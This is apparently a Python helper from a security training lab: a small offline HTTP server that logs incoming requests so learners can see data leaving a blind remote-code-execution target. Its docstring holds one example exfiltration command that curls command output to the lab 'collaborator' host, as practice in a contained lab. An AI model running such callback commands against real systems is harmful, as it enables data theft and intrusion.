#!/usr/bin/env python3
"""
AWPL Lab 01 — tiny out-of-band "collaborator".

A minimal stand-in for interactsh / Burp Collaborator, fully offline and
self-contained. It logs every HTTP request it receives (method, path, query,
headers, body) to stdout, so when the blind-RCE target calls back to it you can
see the data you exfiltrated.

Usage from the victim (inside the lab network):
    curl http://collaborator:9001/?d=$(whoami | base64)

Then read the hits:
    docker compose logs collaborator
    # or browse to http://127.0.0.1:9001/_hits
"""
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from datetime import datetime, timezone

PORT = 9001
HITS = []  # in-memory log, newest last


class Handler(BaseHTTPRequestHandler):
    def _record(self):
        ts = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")
        length = int(self.headers.get("Content-Length", 0) or 0)
        body = self.rfile.read(length).decode("utf-8", "replace") if length else ""
        src = self.client_address[0]
        ua = self.headers.get("User-Agent", "")
        line = (f"[{ts}] {src} {self.command} {self.path}"
                + (f'  ua="{ua}"' if ua else "")
                + (f"  body={body!r}" if body else ""))
        print(line, flush=True)
        HITS.append(line)
        return line

    def _reply(self, text="OK\n"):
        data = text.encode()
        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def do_GET(self):
        if self.path == "/_hits":
            self._record()  # viewing also counts, harmless
            self._reply("=== collaborator hits ===\n" + "\n".join(HITS) + "\n")
            return
        self._record()
        self._reply()

    def do_POST(self):
        self._record()
        self._reply()

    # keep the console clean (we print our own lines)
    def log_message(self, *args):
        pass


if __name__ == "__main__":
    print(f"[collaborator] listening on 0.0.0.0:{PORT} — waiting for callbacks", flush=True)
    ThreadingHTTPServer(("0.0.0.0", PORT), Handler).serve_forever()
